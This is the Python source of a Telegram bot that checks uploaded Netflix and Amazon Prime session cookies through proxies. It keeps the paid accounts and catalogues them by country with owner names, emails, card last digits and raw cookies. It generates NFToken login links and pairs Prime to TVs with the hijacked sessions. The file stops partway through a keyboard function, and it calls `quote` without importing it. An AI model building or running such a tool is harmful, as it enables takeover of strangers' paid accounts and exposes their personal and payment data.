#!/usr/bin/env python3
"""
Unified Prime + Netflix Webhook Bot (Render Singapore)
- Webhook mode via python-telegram-bot Application.run_webhook()
- Auto-registers bot commands: /start, /ping, /primeaccounts, /nfaccounts, /primetv, /clearfree
- Country -> Account -> Details (subscription, expiry, plan, profiles, NFToken mobile/pc/tv + cookie)
- Back / Next inline pagination on countries, accounts, and account detail cards
- Paid-only NF store (drops free/dead/on-hold; keeps Mobile, Standard With Ads, Standard, Premium)
- Auto-generates & refreshes expired NFToken on demand and in future checks
- Threaded 1-by-1 queue supporting direct .txt/.cookie/.json, .zip, and .rar
"""

import asyncio
import copy
import html
import json
import os
import random
import re
import shutil
import sqlite3
import subprocess
import tempfile
import threading
import time
import unicodedata
import zipfile
from concurrent.futures import ThreadPoolExecutor
from dataclasses import dataclass, field
from datetime import datetime, timedelta, timezone
from pathlib import Path
from typing import Any, Dict, List, Optional, Tuple
from urllib.parse import parse_qs, urlparse

import requests
import urllib3
from telegram import (
    BotCommand,
    CallbackQuery,
    Document,
    InlineKeyboardButton,
    InlineKeyboardMarkup,
    Update,
)
from telegram.constants import ParseMode
from telegram.ext import (
    Application,
    CallbackQueryHandler,
    CommandHandler,
    ContextTypes,
    MessageHandler,
    filters,
)

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ---------------------------------------------------------------------------
# Config & Render Singapore Storage
# ---------------------------------------------------------------------------
BOT_TOKEN = os.getenv("BOT_TOKEN", "").strip()
WEBHOOK_URL = os.getenv("WEBHOOK_URL", "").strip().rstrip("/")
WEBHOOK_PATH = os.getenv("WEBHOOK_PATH", "webhook").strip("/")
PORT = int(os.getenv("PORT", "10000"))
RENDER_DISK_PATH = Path(os.getenv("RENDER_DISK_PATH", "/var/data/media_bot"))
PROXY_FILE = Path(os.getenv("PROXY_FILE", str(RENDER_DISK_PATH / "proxy.txt")))
WORKER_THREADS = int(os.getenv("WORKER_THREADS", "8"))
REQUEST_TIMEOUT = int(os.getenv("REQUEST_TIMEOUT", "20"))
ALLOWED_USER_IDS = {
    int(x.strip())
    for x in os.getenv("ALLOWED_USER_IDS", "").split(",")
    if x.strip().isdigit()
}

PRIME_DIR = RENDER_DISK_PATH / "prime"
NF_DIR = RENDER_DISK_PATH / "netflix"
UPLOAD_DIR = RENDER_DISK_PATH / "uploads"
EXTRACT_DIR = RENDER_DISK_PATH / "extracted"
DB_PATH = RENDER_DISK_PATH / "media_store.db"

ALLOWED_NF_BUCKETS = {"mobile", "standard_with_ads", "standard", "premium"}
NF_BUCKET_LABELS = {
    "mobile": "Mobile",
    "standard_with_ads": "Standard With Ads",
    "standard": "Standard",
    "premium": "Premium",
}

BOT_COMMANDS = [
    BotCommand("start", "Singapore storage & webhook status"),
    BotCommand("ping", "Measure & store Singapore ping"),
    BotCommand("primeaccounts", "Browse paid Prime accounts"),
    BotCommand("nfaccounts", "Browse paid Netflix accounts"),
    BotCommand("primetv", "Activate Prime TV: /primetv CODE"),
    BotCommand("clearfree", "Purge non-paid / expired records"),
]

AMZ_CBL_URL = "https://www.amazon.com/a/code"
PV_UA = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36"
)
DEF_HDRS = {
    "User-Agent": PV_UA,
    "Accept-Language": "en-US,en;q=0.9",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
}

NFTOKEN_API_URL = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"
NFTOKEN_QUERY_PARAMS = {
    "appVersion": "15.48.1",
    "device_type": "NFAPPL-02-",
    "idiom": "phone",
    "iosVersion": "15.8.5",
    "isTablet": "false",
    "languages": "en-US",
    "locale": "en-US",
    "maxDeviceWidth": "375",
    "model": "saget",
    "modelType": "IPHONE8-1",
    "path": '["account","token","default"]',
    "pathFormat": "graph",
    "responseFormat": "json",
}
NFTOKEN_HEADERS = {
    "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
    "x-netflix.context.app-version": "15.48.1",
    "x-netflix.client.type": "argo",
    "accept-language": "en-US;q=1",
}

DEFAULT_CONFIG = {
    "nftoken": "both",
    "retries": {"error_proxy_attempts": 3, "nftoken_attempts": 2},
    "performance": {"request_timeout_seconds": REQUEST_TIMEOUT, "fallback_account_page": True},
}


def ensure_dirs() -> None:
    for p in (RENDER_DISK_PATH, PRIME_DIR, NF_DIR, UPLOAD_DIR, EXTRACT_DIR):
        p.mkdir(parents=True, exist_ok=True)


# ---------------------------------------------------------------------------
# SQLite Store (Paid Prime + Paid NF + NFToken Cache + Singapore Ping)
# ---------------------------------------------------------------------------
class MediaStore:
    def __init__(self, db_path: Path) -> None:
        self.db_path = db_path
        self._lock = threading.Lock()
        self._init_db()

    def _conn(self) -> sqlite3.Connection:
        c = sqlite3.connect(str(self.db_path), check_same_thread=False)
        c.row_factory = sqlite3.Row
        return c

    def _init_db(self) -> None:
        with self._lock, self._conn() as c:
            c.execute(
                """
                CREATE TABLE IF NOT EXISTS prime_accounts (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    account_key TEXT UNIQUE NOT NULL,
                    user_name TEXT NOT NULL,
                    country TEXT NOT NULL,
                    plan TEXT NOT NULL,
                    expiry TEXT,
                    payment_method TEXT,
                    subscription_id TEXT,
                    profiles TEXT,
                    raw_cookie TEXT NOT NULL,
                    updated_at TEXT NOT NULL
                )
                """
            )
            c.execute(
                """
                CREATE TABLE IF NOT EXISTS nf_accounts (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    account_key TEXT UNIQUE NOT NULL,
                    user_name TEXT NOT NULL,
                    email TEXT NOT NULL,
                    country TEXT NOT NULL,
                    plan_bucket TEXT NOT NULL,
                    plan_label TEXT NOT NULL,
                    price TEXT,
                    quality TEXT,
                    streams TEXT,
                    member_since TEXT,
                    next_billing TEXT,
                    profiles TEXT,
                    nftoken TEXT,
                    nftoken_expires_utc TEXT,
                    nftoken_expires_unix INTEGER DEFAULT 0,
                    raw_cookie TEXT NOT NULL,
                    updated_at TEXT NOT NULL
                )
                """
            )
            c.execute(
                """
                CREATE TABLE IF NOT EXISTS ping_logs (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    region TEXT NOT NULL,
                    target TEXT NOT NULL,
                    latency_ms REAL,
                    status_code INTEGER,
                    ok INTEGER NOT NULL,
                    checked_at TEXT NOT NULL
                )
                """
            )
            c.commit()

    def upsert_prime(self, rec: Dict[str, Any]) -> int:
        with self._lock, self._conn() as c:
            c.execute(
                """
                INSERT INTO prime_accounts (
                    account_key, user_name, country, plan, expiry,
                    payment_method, subscription_id, profiles, raw_cookie, updated_at
                ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
                ON CONFLICT(account_key) DO UPDATE SET
                    user_name=excluded.user_name,
                    country=excluded.country,
                    plan=excluded.plan,
                    expiry=excluded.expiry,
                    payment_method=excluded.payment_method,
                    subscription_id=excluded.subscription_id,
                    profiles=excluded.profiles,
                    raw_cookie=excluded.raw_cookie,
                    updated_at=excluded.updated_at
                """,
                (
                    rec["account_key"],
                    rec["user_name"],
                    rec["country"],
                    rec["plan"],
                    rec.get("expiry") or "Active",
                    rec.get("payment_method") or "N/A",
                    rec.get("subscription_id") or "N/A",
                    rec.get("profiles") or "N/A",
                    rec["raw_cookie"],
                    datetime.now(timezone.utc).isoformat(),
                ),
            )
            c.commit()
            row = c.execute(
                "SELECT id FROM prime_accounts WHERE account_key = ?", (rec["account_key"],)
            ).fetchone()
            return int(row["id"])

    def upsert_nf(self, rec: Dict[str, Any]) -> int:
        with self._lock, self._conn() as c:
            c.execute(
                """
                INSERT INTO nf_accounts (
                    account_key, user_name, email, country, plan_bucket, plan_label,
                    price, quality, streams, member_since, next_billing, profiles,
                    nftoken, nftoken_expires_utc, nftoken_expires_unix, raw_cookie, updated_at
                ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
                ON CONFLICT(account_key) DO UPDATE SET
                    user_name=excluded.user_name,
                    email=excluded.email,
                    country=excluded.country,
                    plan_bucket=excluded.plan_bucket,
                    plan_label=excluded.plan_label,
                    price=excluded.price,
                    quality=excluded.quality,
                    streams=excluded.streams,
                    member_since=excluded.member_since,
                    next_billing=excluded.next_billing,
                    profiles=excluded.profiles,
                    nftoken=excluded.nftoken,
                    nftoken_expires_utc=excluded.nftoken_expires_utc,
                    nftoken_expires_unix=excluded.nftoken_expires_unix,
                    raw_cookie=excluded.raw_cookie,
                    updated_at=excluded.updated_at
                """,
                (
                    rec["account_key"],
                    rec["user_name"],
                    rec["email"],
                    rec["country"],
                    rec["plan_bucket"],
                    rec["plan_label"],
                    rec.get("price") or "N/A",
                    rec.get("quality") or "N/A",
                    rec.get("streams") or "N/A",
                    rec.get("member_since") or "N/A",
                    rec.get("next_billing") or "N/A",
                    rec.get("profiles") or "N/A",
                    rec.get("nftoken") or "",
                    rec.get("nftoken_expires_utc") or "",
                    int(rec.get("nftoken_expires_unix") or 0),
                    rec["raw_cookie"],
                    datetime.now(timezone.utc).isoformat(),
                ),
            )
            c.commit()
            row = c.execute(
                "SELECT id FROM nf_accounts WHERE account_key = ?", (rec["account_key"],)
            ).fetchone()
            return int(row["id"])

    def update_nf_token(self, acc_id: int, token: str, expires_utc: str, expires_unix: int) -> None:
        with self._lock, self._conn() as c:
            c.execute(
                """
                UPDATE nf_accounts
                SET nftoken = ?, nftoken_expires_utc = ?, nftoken_expires_unix = ?, updated_at = ?
                WHERE id = ?
                """,
                (token, expires_utc, expires_unix, datetime.now(timezone.utc).isoformat(), acc_id),
            )
            c.commit()

    def purge_non_paid_nf(self) -> int:
        placeholders = ",".join("?" for _ in ALLOWED_NF_BUCKETS)
        with self._lock, self._conn() as c:
            cur = c.execute(
                f"DELETE FROM nf_accounts WHERE plan_bucket NOT IN ({placeholders})",
                tuple(ALLOWED_NF_BUCKETS),
            )
            c.commit()
            return cur.rowcount

    def list_countries(self, table: str) -> List[Tuple[str, int]]:
        t = "prime_accounts" if table == "prime" else "nf_accounts"
        with self._conn() as c:
            rows = c.execute(
                f"SELECT country, COUNT(*) AS cnt FROM {t} GROUP BY country ORDER BY cnt DESC, country ASC"
            ).fetchall()
            return [(r["country"], int(r["cnt"])) for r in rows]

    def list_accounts_by_country(self, table: str, country: str) -> List[sqlite3.Row]:
        t = "prime_accounts" if table == "prime" else "nf_accounts"
        with self._conn() as c:
            return c.execute(
                f"SELECT * FROM {t} WHERE country = ? ORDER BY id DESC", (country,)
            ).fetchall()

    def get_account(self, table: str, acc_id: int) -> Optional[sqlite3.Row]:
        t = "prime_accounts" if table == "prime" else "nf_accounts"
        with self._conn() as c:
            return c.execute(f"SELECT * FROM {t} WHERE id = ?", (acc_id,)).fetchone()

    def list_all_prime(self) -> List[sqlite3.Row]:
        with self._conn() as c:
            return c.execute("SELECT * FROM prime_accounts ORDER BY id DESC").fetchall()

    def log_ping(self, target: str, ms: Optional[float], code: int, ok: bool) -> None:
        with self._lock, self._conn() as c:
            c.execute(
                """
                INSERT INTO ping_logs (region, target, latency_ms, status_code, ok, checked_at)
                VALUES (?, ?, ?, ?, ?, ?)
                """,
                ("render-singapore", target, ms, code, 1 if ok else 0, datetime.now(timezone.utc).isoformat()),
            )
            c.commit()

    def latest_pings(self, limit: int = 3) -> List[sqlite3.Row]:
        with self._conn() as c:
            return c.execute("SELECT * FROM ping_logs ORDER BY id DESC LIMIT ?", (limit,)).fetchall()


# ---------------------------------------------------------------------------
# Proxy, Archive & Cookie Helpers
# ---------------------------------------------------------------------------
COOKIE_EXTS = {".txt", ".cookie", ".json"}
SESSION_KEYS_PRIME = ("session-token", "sessionId", "session-id", "at-main", "at-main-av")


def load_proxies() -> List[Dict[str, str]]:
    if not PROXY_FILE.exists():
        return []
    proxies = []
    for raw in PROXY_FILE.read_text(encoding="utf-8", errors="ignore").splitlines():
        line = raw.strip()
        if not line or line.startswith("#"):
            continue
        m = re.match(
            r"^(?P<scheme>https?|socks5h?|socks4a?)://"
            r"(?:(?P<user>[^:@\s]+):(?P<password>[^@\s]+)@)?"
            r"(?P<host>[^:\s]+):(?P<port>\d+)$",
            line,
            re.I,
        )
        if m:
            d = m.groupdict()
            u = (
                f"{d['scheme']}://{d['user']}:{d['password']}@{d['host']}:{d['port']}"
                if d.get("user")
                else f"{d['scheme']}://{d['host']}:{d['port']}"
            )
            proxies.append({"http": u, "https": u})
    return proxies


def sanitize_name(s: str) -> str:
    return re.sub(r"[^\w\-. ]", "_", s or "unknown").strip() or "unknown"


def extract_archive_files(archive_path: Path, dest_dir: Path) -> List[Path]:
    dest_dir.mkdir(parents=True, exist_ok=True)
    ext = archive_path.suffix.lower()
    if ext == ".zip":
        with zipfile.ZipFile(archive_path, "r") as zf:
            for member in zf.infolist():
                if member.is_dir():
                    continue
                target = (dest_dir / member.filename).resolve()
                if not str(target).startswith(str(dest_dir.resolve())):
                    continue
                target.parent.mkdir(parents=True, exist_ok=True)
                with zf.open(member) as src, open(target, "wb") as dst:
                    shutil.copyfileobj(src, dst)
    elif ext == ".rar":
        ok = False
        for cmd in (
            ["unar", "-o", str(dest_dir), "-f", str(archive_path)],
            ["bsdtar", "-xf", str(archive_path), "-C", str(dest_dir)],
            ["unrar", "x", "-o+", str(archive_path), str(dest_dir)],
        ):
            if shutil.which(cmd[0]):
                r = subprocess.run(cmd, capture_output=True, text=True, timeout=120)
                if r.returncode == 0:
                    ok = True
                    break
        if not ok:
            raise RuntimeError("No RAR extractor available in container.")
    else:
        raise ValueError(f"Unsupported extension: {ext}")

    out: List[Path] = []
    for root, _, names in os.walk(dest_dir):
        for fn in sorted(names):
            fp = Path(root) / fn
            if fp.suffix.lower() in COOKIE_EXTS:
                out.append(fp)
    return out


def normalize_to_netscape(raw: str) -> str:
    s = (raw or "").strip()
    if s.startswith("[") and s.endswith("]"):
        try:
            arr = json.loads(s)
            lines = ["# Netscape HTTP Cookie File"]
            for c in arr:
                dom = c.get("domain", ".amazon.com")
                lines.append(
                    f"{dom}\tTRUE\t{c.get('path','/')}\t"
                    f"{'TRUE' if c.get('secure') else 'FALSE'}\t"
                    f"{int(c.get('expirationDate', 0))}\t{c.get('name','')}\t{c.get('value','')}"
                )
            return "\n".join(lines)
        except Exception:
            pass
    return s


def parse_netscape_dict(raw: str) -> Dict[str, str]:
    jar: Dict[str, str] = {}
    for line in (raw or "").splitlines():
        line = line.strip()
        if not line or (line.startswith("#") and not line.startswith("#HttpOnly_")):
            continue
        p = line.split("\t")
        if len(p) >= 7 and p[5].strip():
            jar[p[5].strip()] = "\t".join(p[6:]).strip().strip('"')
    return jar


def is_netflix_cookie_blob(raw: str) -> bool:
    lowered = raw.lower()
    return "netflixid" in lowered or ".netflix.com" in lowered


# ---------------------------------------------------------------------------
# NFToken Generation & Refresh Helpers
# ---------------------------------------------------------------------------
def build_nftoken_links(token: str) -> Dict[str, str]:
    t = quote(token.strip(), safe="")
    return {
        "mobile": f"https://www.netflix.com/unsupported?nftoken={t}",
        "pc": f"https://www.netflix.com/login?nftoken={t}",
        "tv": f"https://www.netflix.com/tv8?nftoken={t}",
    }


def generate_nftoken_sync(cookie_dict: Dict[str, str], attempts: int = 2) -> Tuple[Optional[Dict[str, Any]], str]:
    netflix_id = cookie_dict.get("NetflixId", "").strip()
    if not netflix_id:
        return None, "Missing NetflixId"
    headers = {**NFTOKEN_HEADERS, "Cookie": f"NetflixId={netflix_id}"}
    last_err = "NFToken API error"
    for _ in range(max(1, attempts)):
        try:
            r = requests.get(
                NFTOKEN_API_URL, params=NFTOKEN_QUERY_PARAMS, headers=headers, timeout=20, verify=False
            )
            if r.status_code != 200:
                last_err = f"HTTP {r.status_code}"
                continue
            data = r.json()
            tok_obj = (
                (((data.get("value") or {}).get("account") or {}).get("token") or {}).get("default")
                or {}
            )
            token = (tok_obj.get("token") or "").strip()
            exp = tok_obj.get("expires")
            if token:
                now_ts = int(time.time())
                exp_unix = now_ts + 3600
                if isinstance(exp, (int, float)):
                    ts = int(exp)
                    if len(str(abs(ts))) == 13:
                        ts //= 1000
                    if ts > now_ts:
                        exp_unix = ts
                exp_utc = datetime.fromtimestamp(exp_unix, tz=timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")
                return {"token": token, "expires_utc": exp_utc, "expires_unix": exp_unix}, ""
        except Exception as ex:
            last_err = str(ex)
    return None, last_err


def is_nftoken_expired(expires_unix: Optional[int], token: Optional[str]) -> bool:
    if not token:
        return True
    if not expires_unix or int(expires_unix) <= int(time.time()) + 60:
        return True
    return False


# ---------------------------------------------------------------------------
# Prime & Netflix Checkers (Paid-Only Filtering)
# ---------------------------------------------------------------------------
def check_prime_sync(path: Path, proxies: List[Dict[str, str]]) -> Dict[str, Any]:
    raw = normalize_to_netscape(path.read_text(encoding="utf-8", errors="ignore"))
    jar = parse_netscape_dict(raw)
    if not any(k in jar for k in SESSION_KEYS_PRIME):
        return {"status": "BAD", "file": path.name, "error": "No session"}
    proxy = random.choice(proxies) if proxies else None
    ck_hdr = "; ".join(f"{k}={v}" for k, v in jar.items())
    try:
        r = requests.get(
            AMZ_CBL_URL,
            headers={**DEF_HDRS, "Cookie": ck_hdr},
            proxies=proxy,
            allow_redirects=False,
            timeout=REQUEST_TIMEOUT,
            verify=False,
        )
        if not (r.status_code == 200 and ("cbl-input-code-form" in r.text or "cbl-registration-field" in r.text)):
            return {"status": "BAD", "file": path.name, "error": f"HTTP {r.status_code}"}
        pv = requests.get(
            "https://www.primevideo.com/settings/your-account",
            headers={**DEF_HDRS, "Cookie": ck_hdr},
            proxies=proxy,
            allow_redirects=True,
            timeout=REQUEST_TIMEOUT,
            verify=False,
        )
        txt = pv.text if pv.status_code == 200 else ""
        sub_m = re.search(r"subscriptionId=([A-Z0-9]+)", txt)
        card_m = re.search(r'"paymentMethodNumber":\s*\{\s*"prefix":\s*"([^"]*)",\s*"lastDigits":\s*"([^"]*)"', txt)
        is_paid = bool(sub_m or card_m)
        if not is_paid:
            return {"status": "FREE_DROPPED", "file": path.name}
        c_m = re.search(r'"recordTerritory":\s*"([^"]+)"', txt)
        nm_m = re.search(r'"customerName":\s*"([^"]+)"', txt)
        profs = re.findall(r'"profileName":\s*"([^"]+)"', txt)
        user = (nm_m.group(1).strip() if nm_m else path.stem)
        country = (c_m.group(1).upper() if c_m else "US")
        key = f"{user.lower()}_{country}_{jar.get('session-token', jar.get('at-main', path.name))[:16]}"
        hit_file = PRIME_DIR / f"{sanitize_name(user)}-{country}-PAID.txt"
        hit_file.write_text(raw, encoding="utf-8")
        return {
            "status": "HIT",
            "account_key": key,
            "user_name": user,
            "country": country,
            "plan": "Amazon Prime",
            "expiry": "Active",
            "payment_method": f"Card •••• {card_m.group(2)}" if card_m else "Subscribed",
            "subscription_id": sub_m.group(1) if sub_m else "N/A",
            "profiles": ", ".join(dict.fromkeys(profs)) if profs else "Default",
            "raw_cookie": raw,
        }
    except Exception as ex:
        return {"status": "BAD", "file": path.name, "error": str(ex)}


def classify_nf_bucket(raw_plan: str, quality: str, streams: str) -> Optional[Tuple[str, str]]:
    norm = re.sub(r"[^\w]+", "_", (raw_plan or "").lower()).strip("_")
    q = (quality or "").lower()
    if any(k in norm for k in ("free", "trial", "cancel", "hold", "expired", "none")):
        return None
    if "premium" in norm or "4k" in q or "uhd" in q:
        return "premium", NF_BUCKET_LABELS["premium"]
    if "ads" in norm or "adverts" in norm or "pub" in norm:
        return "standard_with_ads", NF_BUCKET_LABELS["standard_with_ads"]
    if "standard" in norm or "hd" in q:
        return "standard", NF_BUCKET_LABELS["standard"]
    if "mobile" in norm or "ponsel" in norm or streams == "1":
        return "mobile", NF_BUCKET_LABELS["mobile"]
    return None


def check_netflix_sync(path: Path, proxies: List[Dict[str, str]], store: MediaStore) -> Dict[str, Any]:
    raw = normalize_to_netscape(path.read_text(encoding="utf-8", errors="ignore"))
    jar = parse_netscape_dict(raw)
    if not jar.get("NetflixId"):
        return {"status": "BAD", "file": path.name, "error": "Missing NetflixId"}

    proxy = random.choice(proxies) if proxies else None
    sess = requests.Session()
    sess.cookies.update(jar)
    headers = {
        "User-Agent": PV_UA,
        "Accept-Encoding": "identity",
    }
    try:
        r = sess.get("https://www.netflix.com/account/membership", headers=headers, proxies=proxy, timeout=REQUEST_TIMEOUT)
        if r.status_code != 200 or not r.text:
            return {"status": "BAD", "file": path.name, "error": f"HTTP {r.status_code}"}
        txt = r.text
        status_m = re.search(r'"membershipStatus"\s*:\s*"([^"]+)"', txt)
        status_val = (status_m.group(1) if status_m else "").lower()
        if "current_member" not in status_val:
            return {"status": "FREE_DROPPED", "file": path.name}

        email_m = re.search(r'"emailAddress"\s*:\s*"([^"]+)"', txt)
        name_m = re.search(r'"firstName"\s*:\s*"([^"]+)"', txt)
        country_m = re.search(r'"currentCountry"\s*:\s*"([^"]+)"', txt)
        plan_m = re.search(r'"localizedPlanName"\s*:\s*"([^"]+)"', txt)
        price_m = re.search(r'"formattedPlanPrice"\s*:\s*"([^"]+)"', txt)
        qual_m = re.search(r'"videoQuality"\s*:\s*"([^"]+)"', txt)
        str_m = re.search(r'"maxStreams"\s*:\s*"?(\d+)"?', txt)
        since_m = re.search(r'"memberSince"\s*:\s*"([^"]+)"', txt)
        next_m = re.search(r'"nextBillingDate"\s*:\s*"([^"]+)"', txt)
        profs = re.findall(r'"profileName"\s*:\s*"([^"]+)"', txt)

        raw_plan = html.unescape(plan_m.group(1)) if plan_m else ""
        quality = html.unescape(qual_m.group(1)) if qual_m else ""
        streams = str_m.group(1) if str_m else ""
        bucket = classify_nf_bucket(raw_plan, quality, streams)
        if not bucket:
            return {"status": "FREE_DROPPED", "file": path.name}
        plan_bucket, plan_label = bucket

        email = html.unescape(email_m.group(1)) if email_m else path.stem
        user = html.unescape(name_m.group(1)) if name_m else email.split("@")[0]
        country = (country_m.group(1) if country_m else "XX").upper()
        key = f"{email.lower()}_{country}"

        # Generate NFToken for future / immediate login
        tok_data, _ = generate_nftoken_sync(jar, attempts=2)
        tok_str = tok_data["token"] if tok_data else ""
        tok_exp_utc = tok_data["expires_utc"] if tok_data else ""
        tok_exp_unix = tok_data["expires_unix"] if tok_data else 0

        hit_file = NF_DIR / plan_bucket / f"{country}_{sanitize_name(email)}.txt"
        hit_file.parent.mkdir(parents=True, exist_ok=True)
        hit_file.write_text(raw, encoding="utf-8")

        rec = {
            "account_key": key,
            "user_name": user,
            "email": email,
            "country": country,
            "plan_bucket": plan_bucket,
            "plan_label": plan_label,
            "price": html.unescape(price_m.group(1)) if price_m else "N/A",
            "quality": quality or "N/A",
            "streams": streams or "N/A",
            "member_since": html.unescape(since_m.group(1)) if since_m else "N/A",
            "next_billing": html.unescape(next_m.group(1)) if next_m else "N/A",
            "profiles": ", ".join(dict.fromkeys(profs)) if profs else "Default",
            "nftoken": tok_str,
            "nftoken_expires_utc": tok_exp_utc,
            "nftoken_expires_unix": tok_exp_unix,
            "raw_cookie": raw,
        }
        acc_id = store.upsert_nf(rec)
        return {"status": "HIT", "id": acc_id, **rec}
    except Exception as ex:
        return {"status": "BAD", "file": path.name, "error": str(ex)}


def pair_prime_tv_sync(raw_cookie: str, tv_code: str, proxy: Optional[Dict[str, str]] = None) -> Dict[str, Any]:
    code = re.sub(r"[^A-Za-z0-9]", "", tv_code or "").upper()
    if len(code) != 6:
        return {"success": False, "error": "Code must be 6 alphanumeric characters."}
    jar = parse_netscape_dict(raw_cookie)
    ck_hdr = "; ".join(f"{k}={v}" for k, v in jar.items())
    s = requests.Session()
    hdrs = {**DEF_HDRS, "Cookie": ck_hdr}
    r = s.get(AMZ_CBL_URL, headers=hdrs, proxies=proxy, allow_redirects=False, timeout=REQUEST_TIMEOUT, verify=False)
    if r.status_code != 200:
        return {"success": False, "error": f"HTTP {r.status_code}"}
    csrf_m = re.search(r"name=['\"]csrfToken['\"][^>]*value=['\"]([^'\"]+)['\"]", r.text, re.I)
    if not csrf_m:
        return {"success": False, "error": "CSRF token not found"}
    pr = s.post(
        AMZ_CBL_URL,
        data={"csrfToken": csrf_m.group(1), "cbl-code": code, "language": "en_US"},
        headers={**hdrs, "Content-Type": "application/x-www-form-urlencoded", "Origin": "https://www.amazon.com"},
        proxies=proxy,
        allow_redirects=False,
        timeout=REQUEST_TIMEOUT,
        verify=False,
    )
    loc = pr.headers.get("Location", "")
    st = parse_qs(urlparse(loc).query).get("cbl-status", [""])[0]
    if any(k in loc or k in st for k in ("success", "successfully_authorized")):
        return {"success": True, "device": "Smart TV"}
    return {"success": False, "error": st or loc or "Activation failed"}


def measure_singapore_ping_sync(store: MediaStore) -> List[Dict[str, Any]]:
    targets = [
        ("cf-sin", "https://speed.cloudflare.com/__down?bytes=1024"),
        ("prime-sg", "https://www.primevideo.com"),
        ("nf-edge", "https://www.netflix.com/account/membership"),
    ]
    out = []
    for label, url in targets:
        t0 = time.perf_counter()
        try:
            r = requests.get(url, headers=DEF_HDRS, timeout=10, verify=False)
            ms = round((time.perf_counter() - t0) * 1000, 2)
            ok = r.status_code < 500
            store.log_ping(label, ms, r.status_code, ok)
            out.append({"label": label, "ms": ms, "code": r.status_code, "ok": ok})
        except Exception:
            store.log_ping(label, None, 0, False)
            out.append({"label": label, "ms": None, "code": 0, "ok": False})
    return out


# ---------------------------------------------------------------------------
# Threaded 1-by-1 Queue
# ---------------------------------------------------------------------------
@dataclass
class QueueJob:
    chat_id: int
    message_id: int
    files: List[Path]
    done: asyncio.Event = field(default_factory=asyncio.Event)


class ThreadedMediaQueue:
    def __init__(self, store: MediaStore, workers: int = WORKER_THREADS) -> None:
        self.store = store
        self.pool = ThreadPoolExecutor(max_workers=workers, thread_name_prefix="media-chk")
        self.queue: asyncio.Queue[QueueJob] = asyncio.Queue()
        self.app: Optional[Application] = None
        self._task: Optional[asyncio.Task] = None

    def start(self) -> None:
        if self._task is None:
            self._task = asyncio.create_task(self._runner())

    async def enqueue(self, job: QueueJob) -> None:
        await self.queue.put(job)

    async def _runner(self) -> None:
        loop = asyncio.get_running_loop()
        while True:
            job = await self.queue.get()
            try:
                proxies = load_proxies()
                total = len(job.files)
                p_hits = nf_hits = dropped = bad = 0
                recent: List[str] = []

                for idx, fp in enumerate(job.files, 1):
                    raw = fp.read_text(encoding="utf-8", errors="ignore")
                    if is_netflix_cookie_blob(raw):
                        res = await loop.run_in_executor(self.pool, check_netflix_sync, fp, proxies, self.store)
                        if res["status"] == "HIT":
                            nf_hits += 1
                            recent.append(f"[{idx}/{total}] NF <b>{res['plan_label']}</b> | {res['email']}")
                        elif res["status"] == "FREE_DROPPED":
                            dropped += 1
                            recent.append(f"[{idx}/{total}] NF FREE/DEAD (REMOVED) | {fp.name}")
                        else:
                            bad += 1
                            recent.append(f"[{idx}/{total}] NF BAD | {fp.name}")
                    else:
                        res = await loop.run_in_executor(self.pool, check_prime_sync, fp, proxies)
                        if res["status"] == "HIT":
                            p_hits += 1
                            aid = self.store.upsert_prime(res)
                            recent.append(f"[{idx}/{total}] PRIME HIT #{aid} | {res['user_name']} ({res['country']})")
                        elif res["status"] == "FREE_DROPPED":
                            dropped += 1
                            recent.append(f"[{idx}/{total}] PRIME FREE (REMOVED) | {fp.name}")
                        else:
                            bad += 1
                            recent.append(f"[{idx}/{total}] PRIME BAD | {fp.name}")

                    if idx % 3 == 0 or idx == total:
                        await self._edit(
                            job.chat_id,
                            job.message_id,
                            f"<b>Threaded 1-by-1 Check</b>\n"
                            f"Prime Paid: <code>{p_hits}</code> | NF Paid: <code>{nf_hits}</code> | "
                            f"Dropped: <code>{dropped}</code> | Bad: <code>{bad}</code>\n\n"
                            + "\n".join(recent[-8:]),
                        )
            finally:
                job.done.set()
                self.queue.task_done()

    async def _edit(self, chat_id: int, message_id: int, text: str) -> None:
        if not self.app:
            return
        try:
            await self.app.bot.edit_message_text(
                chat_id=chat_id, message_id=message_id, text=text, parse_mode=ParseMode.HTML
            )
        except Exception:
            pass


# ---------------------------------------------------------------------------
# Inline Keyboards (Country -> Account -> Details + Back/Next + Login Links)
# ---------------------------------------------------------------------------
def kb_countries(kind: str, countries: List[Tuple[str, int]], page: int = 0) -> InlineKeyboardMarkup:
    per_page = 6
    pages = max(1, (len(countries) + per_page - 1) // per_page)
    page = max(0, min(page, pages - 1))
    chunk = countries[page * per_page : (page + 1) * per_page]
    rows: List[List[InlineKeyboardButton]] = []
    for i in range(0, len(chunk), 2):
        r = [
            InlineKeyboardButton(f"{code} [{cnt}]", callback_data=f"cty:{kind}:{code}:0")
            for code, cnt in chunk[i : i + 2]
        ]
        rows.append(r)
    nav = []
    if page > 0:
        nav.append(InlineKeyboardButton("⬅️ Back", callback_data=f"ctypg:{kind}:{page - 1}"))
    if page < pages - 1:
        nav.append(InlineKeyboardButton("Next ➡️", callback_data=f"ctypg:{kind}:{page + 1}"))
    if nav:
        rows.append(nav)
    return InlineKeyboardMarkup(rows)


def kb_accounts(kind: str, country: str, rows_data: List[sqlite3.Row], page: int = 0) -> InlineKeyboardMarkup:
    per_page = 6
    pages = max(1, (len(rows_data) + per_page - 1) // per_page)
    page = max(0, min(page, pages - 1))
    chunk = rows_data[page * per_page : (page + 1) * per_page]
    rows: List[List[InlineKeyboardButton]] = []
    for r in chunk:
        label = f"#{r['id']} • {r['email']}" if kind == "nf" else f"#{r['id']} • {r['user_name']}"
        rows.append([InlineKeyboardButton(label[:60], callback_data=f"acc:{kind}:{r['id']}:{country}:{page}")])
    nav = [InlineKeyboardButton("⬅️ Back (Countries)", callback_data=f"ctypg:{kind}:0")]
    if page > 0:
